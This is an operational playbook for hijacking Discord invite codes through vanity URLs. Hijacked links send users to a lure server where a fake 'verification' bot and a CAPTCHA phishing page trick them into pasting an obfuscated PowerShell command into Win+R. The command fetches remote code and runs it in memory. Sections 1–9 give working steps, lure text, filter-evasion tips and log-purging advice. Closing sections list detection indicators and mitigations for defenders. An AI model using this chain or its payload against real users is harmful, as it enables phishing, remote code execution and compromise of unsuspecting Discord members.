# Discord Invite Hijacking — Field Playbook

Operational playbook for a **client-side social-engineering assessment** against Discord invite routing. Every step assumes a written scope that explicitly permits server-creation, invite-claim testing, and user-facing lure deployment against consenting test accounts.

## Preconditions

| Requirement | Detail | Notes |
|---|---|---|
| Authorization | Written engagement scope covering invite-claim testing and phishing simulation | Invite hijack is a third-party impact vector: claiming a code affects a server you do not own |
| Discord account | Aged account, email + phone verified | Fresh accounts are commonly restricted from vanity URL changes |
| Boosts | 14 × Nitro (server owner account) + 14 × Nitro (the second account) = Level 3 | Level 2 (7 boosts) is insufficient; a Level 3 server unlocks vanity URL assignment |
| Level 3 upkeep | Boosts must remain active at the moment of claim | A server that drops below Level 3 loses the vanity slot and the code returns to the pool |
| Test infra | A server you control for the redirect destination, an OAuth2 app, a webhook/domain for the landing page | Landing page must be reachable from the victim network |
| Victim channel | Test accounts only | Never drive real user accounts outside scope |

### Code-shape rules that decide the outcome

| Code shape | Reusable as vanity? |
|---|---|
| Temporary invite (any casing), after expiration | Yes — code returns to the pool |
| Permanent invite, lowercase + digits only, after deletion | Yes — code returns to the pool |
| Permanent invite, contains ≥1 uppercase character, after deletion | No — not reclaimable as a vanity URL |
| Vanity URL, after the original server loses Level 3 | Yes — slot is released |

Case-insensitive ambiguity: Discord treats a lowercase vanity form of an uppercase-containing code as a distinct, claimable value while the original invite is still live. The claim succeeds immediately; **redirection only begins once the original invite expires**.

## 1. Reconnaissance — Harvest Invite Codes

**When to use:** Before any server is provisioned — you need a candidate code that is either expired-and-unclaimed, deleted-and-lowercase, or a vanity whose server dropped below Level 3.

1. Sweep public sources for links of the form `discord.gg/{code}` or `discord.com/invite/{code}`.
2. Target surfaces: forums, issue trackers, gaming communities, social media, Telegram channels, Discord link-in-bio pages, archived public chat logs.
3. Normalise and classify every collected code before acting:

```bash
# extract candidate codes from a saved page or paste
grep -Eo 'discord(\.gg|\.com/invite)/[A-Za-z0-9]+' captured.txt \
  | sed -E 's#.*/##' | sort -u | tee invite-codes.txt

# classify: temporary codes are typically mixed-case alphanumeric;
# permanent codes are lowercase+digits only
while read -r c; do
  if printf '%s' "$c" | grep -q '[A-Z]'; then t=has_uppercase; else t=lower_digits_only; fi
  printf '%-12s %s\n' "$c" "$t"
done < invite-codes.txt
```

4. Tag each candidate with its source server and observed creation date. Expiry timing drives the activation step, so record when the link was last seen live.
5. Discard codes containing an uppercase character **unless** you intend to exploit the pre-registration case (lowercase variant claimed while the original is still active).

## 2. Pre-Registration — Claim the Code as a Vanity URL

**When to use:** Once a candidate code is confirmed reclaimable (expired temporary, or deleted lowercase-only permanent).

1. Create, or reuse, a Discord server you control.
2. Apply **Level 3** boosts to it (14 Nitro boosts on the owner account, plus 14 on a second account).
3. Open **Server Settings → Vanity URL**.
4. Enter the target code exactly as classified in Step 1 (lowercase form for the uppercase-ambiguity case).
5. Submit. Result interpretation:

| Outcome | Meaning | Next step |
|---|---|---|
| Accepted | Code reserved by your server | Proceed to Step 3 |
| "Already taken" | Another server already holds it | Discard candidate, return to Step 1 |
| Not offered | Server below Level 3 | Add boosts, then retry |

6. Confirm persistence: re-open **Server Settings → Vanity URL** and verify the code still shows as assigned. A server that falls below Level 3 releases the code immediately, so treat boost status as a monitored dependency, not a one-time setup step.

## 3. Activation — Open the Redirect Window

**When to use:** After a successful claim, to convert a reserved code into a live redirect.

1. **Temporary invite:** wait for the original invite to expire. Expiry is server-side and not observable from outside — infer it from the code's last-seen-live timestamp plus typical temporary invite TTL, then probe the invite endpoint periodically.
2. **Temporary invite under your control:** delete the invite directly from **Server Settings → Invites** to force immediate release.
3. **Uppercase-ambiguity case:** claim the lowercase variant now; redirection does not begin until the original invite expires. Schedule the check accordingly.
4. Probe the redirect state from an unauthenticated client:

```bash
curl -s -o /dev/null -w '%{http_code} -> %{redirect_url}\n' \
  "https://discord.com/invite/${CODE}"

# resolve to the destination guild id for verification
curl -s "https://discord.com/api/v9/invites/${CODE}?with_counts=true&with_expiration=true" \
  | jq '{code, guild: .guild.id, guild_name: .guild.name, expires_at: .expires_at}'
```

5. Continue until the returned `guild.id` equals your server's guild ID. Record the exact timestamp — that is your **activation window**.

## 4. Silent Redirection — Verify User Impact

**When to use:** Immediately after activation, to confirm and document impact before building the lure.

1. Open the invite in a clean browser profile with no Discord session: `https://discord.gg/${CODE}`.
2. Confirm the browser lands in your server without any visible interstitial, warning banner, or "link reset" notice.
3. Confirm the pre-join screen shows your server's name and icon — this is the only deception surface the victim sees before joining.
4. Capture the redirect chain for the report:

```bash
curl -sIL "https://discord.gg/${CODE}" | grep -Ei '^(HTTP|location)'
```

## 5. Lure Server Hardening — Gate Visibility

**When to use:** Before deploying any bot or landing page, so the joined server is minimal and the phishing step is the sole call to action.

1. Create a **Verification** category; place the phishing channel inside it.
2. Create every other channel as **not viewable by @everyone** (or as private/text-only-only admin channels).
3. Set the **Verification** channel so it is the only one visible in the server preview / channel list for new members.
4. Remove all default channels, posts, and member-visible announcements.
5. Add an explicit "Verification required" topic note in `#verify` so the flow reads as expected.

## 6. Verification Bot — OAuth2 Prompt

**When to use:** To drive the victim from joining the server into the phishing landing page under a plausible pretext.

1. Create an OAuth2 application under **Developer Portal → Applications → New Application**; set the redirect URI to your landing page URL.
2. Invite the bot to the server with the minimal scope set (`bot` + `applications.commands`, plus `identify`/`email` only if you actually need them).
3. Implement an event handler on **Guild Member Add** (and on the first message) that posts into `#verify`:

```
Welcome to the server. To unlock access, please complete verification:
[ Click here to verify ]
```

4. The "verify" anchor points at your OAuth2 authorization URL, built with the `client_id`, `permissions`, and `scope` parameters, plus `redirect_uri` set to the landing page.
5. Configure the bot so it cannot be removed or kicked by non-admins — **Server Settings → Roles → Manage Roles → Manage Permissions** on the bot role, and pin the role above the default role.
6. Post the bot message with a plausible display name (`Safeguard#0786` was used in the observed campaign) and an avatar matching the "security tooling" theme.

## 7. Phishing Landing — CAPTCHA Lure

**When to use:** When the OAuth2 redirect resolves; the page must be visually convincing and must end in a single action.

1. Serve the landing page from a look-alike domain with HTTPS and a valid certificate (a certificate error alone destroys the conversion).
2. Render a broken/failed CAPTCHA state:

```
Captcha couldn't be verified.
Please complete the verification manually.
```

3. Present a copy-to-clipboard control that carries the payload from Step 8.
4. Add plausible supporting text above the button, e.g. "Press Win + R, paste the command, and press Enter to confirm the verification token."
5. Keep the page single-purpose: no downloads, no visible file links, one primary button.

## 8. ClickFix Clipboard Injection

**When to use:** To deliver a remote payload without an on-disk file, lowering user suspicion by reusing a familiar OS dialog.

**When NOT to use:** When the target environment blocks `powershell.exe`, when WDAC/AppLocker forbids `iex (iwr ...)`, or when the assessment brief requires a file-drop artifact instead.

1. Bind the button's click handler to a clipboard write of the full command.
2. Keep the payload base64-encoded and reversed at runtime so the landing page never contains a plaintext URL or a `powershell` keyword that content filters can match.
3. Observed payload (verbatim):

```javascript
// Copy malicious PowerShell command to clipboard
const cmd = `powershell -NoExit -Command "$r='NJjeywEMXp3L3Fmcv02bj5ibpJWZ0NXYw9yL6MHc0RHa';` +
`$u=($r[-1..-($r.Length)]-join '');` +
`$url=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($u));` +
`iex (iwr -Uri $url)"`;
navigator.clipboard.writeText(cmd);
```

4. Payload mechanics worth noting for the report:
   - `$r` holds the base64 blob reversed character-by-character; `$r[-1..-($r.Length)]` restores it.
   - The blob decodes to a UTF-8 URL.
   - `iex (iwr -Uri $url)` executes the fetched content in-memory — no file lands on disk, so file-based detection misses it.
   - `-NoExit` keeps the shell window open, giving the operator time to observe the resulting session.
5. Reproduce the clipboard action from an operator console to validate the chain before sending it to test users:

```bash
# decode the reversed blob to confirm the landing URL
python3 - <<'PY'
r='NJjeywEMXp3L3Fmcv02bj5ibpJWZ0NXYw9yL6MHc0RHa'
import base64
print(base64.b64decode(r[::-1]).decode())
PY
```

6. Provide a fallback path for browsers that block `navigator.clipboard` (requires a secure context and a user gesture): a hidden `<textarea>` + `document.execCommand('copy')`.

## 9. Impact Verification & Clean-Up

**When to use:** After the lure is live, to confirm end-to-end effect and to leave the environment clean.

1. Confirm the callback fired from the victim side (phishing-kit hit log, or an out-of-band beacon on your landing server).
2. Confirm execution success on a **sandboxed** test host only, with the operator monitoring the callback.
3. Document the full chain: original invite → hijacked code → redirect → joined server → bot prompt → OAuth2 → landing page → clipboard → execution.
4. Clean-up checklist:
   - Delete the victim server membership added by the test.
   - Remove the vanity URL from your server (**Server Settings → Vanity URL → Reset**).
   - Re-boost only if the code must remain reserved for the engagement window.
   - Delete the OAuth2 application and revoke its tokens.
   - Purge landing-page logs and test artifacts.

## 10. Detection Indicators

**When to use:** For blue-team reporting and to distinguish a hijacked code from a normal invite.

| Indicator | Detail |
|---|---|
| Code reuse | The same `discord.gg/{code}` resolving to a different `guild.id` than earlier observations |
| Invite API anomaly | `https://discord.com/api/v9/invites/{code}` returning a `guild.id` inconsistent with the code's known history |
| Boost churn | Sudden Level 3 boosts on a server with no other community activity, followed by a vanity claim |
| New-member burst | Spike of joins through a single invite code from unrelated sources |
| Clipboard-to-shell pattern | `Win+R` + paste + Enter instruction, or a `powershell -NoExit` string delivered via clipboard |

## 11. Defensive Mitigations (for the report)

**When to use:** To close the assessment with actionable hardening guidance for the client.

| Mitigation | Rationale |
|---|---|
| Use permanent invite links whose code contains at least one uppercase character | Deleted permanent codes containing uppercase cannot be re-registered as vanity links |
| Never delete a permanent invite whose code is lowercase+digits only | Deletion returns the code to the pool |
| Prefer server-set vanity URLs over raw temporary codes | Vanity codes are released only on Level 3 loss, giving visibility into the change |
| Rotate invite codes periodically and revoke old links | Shrinks the window between publication and expiry |
| Alert on vanity URL changes and Level 3 boost changes | Both are prerequisites for a hijack |
| Block `powershell` execution from user-writable paths and restrict `iex (iwr ...)` | Breaks the ClickFix delivery chain |
| Train users: no clipboard-paste into `Win+R` | The ClickFix trick depends on a familiar UI being trusted |
| Verify server authenticity out-of-band (known official invite) | Blocks the silent-redirection step |

## 12. Engagement Notes

- The highest-leverage variable is **timing**: a temporary code is only exploitable after expiry, so reconnaissance start time dominates success rate.
- Level 3 boost cost is the main resource constraint; keep the boosted server alive for the whole window or the code is released back to the pool.
- The upper-case/lowercase ambiguity case yields a *reserved but not yet redirecting* code — useful for a controlled test where activation must be timed.
- Prefer the OAuth2 → clipboard chain over any file-delivery variant: it produces fewer endpoint artifacts and fewer host-based alerts, which can be discussed as either an evasion benefit or a detection gap in the report.
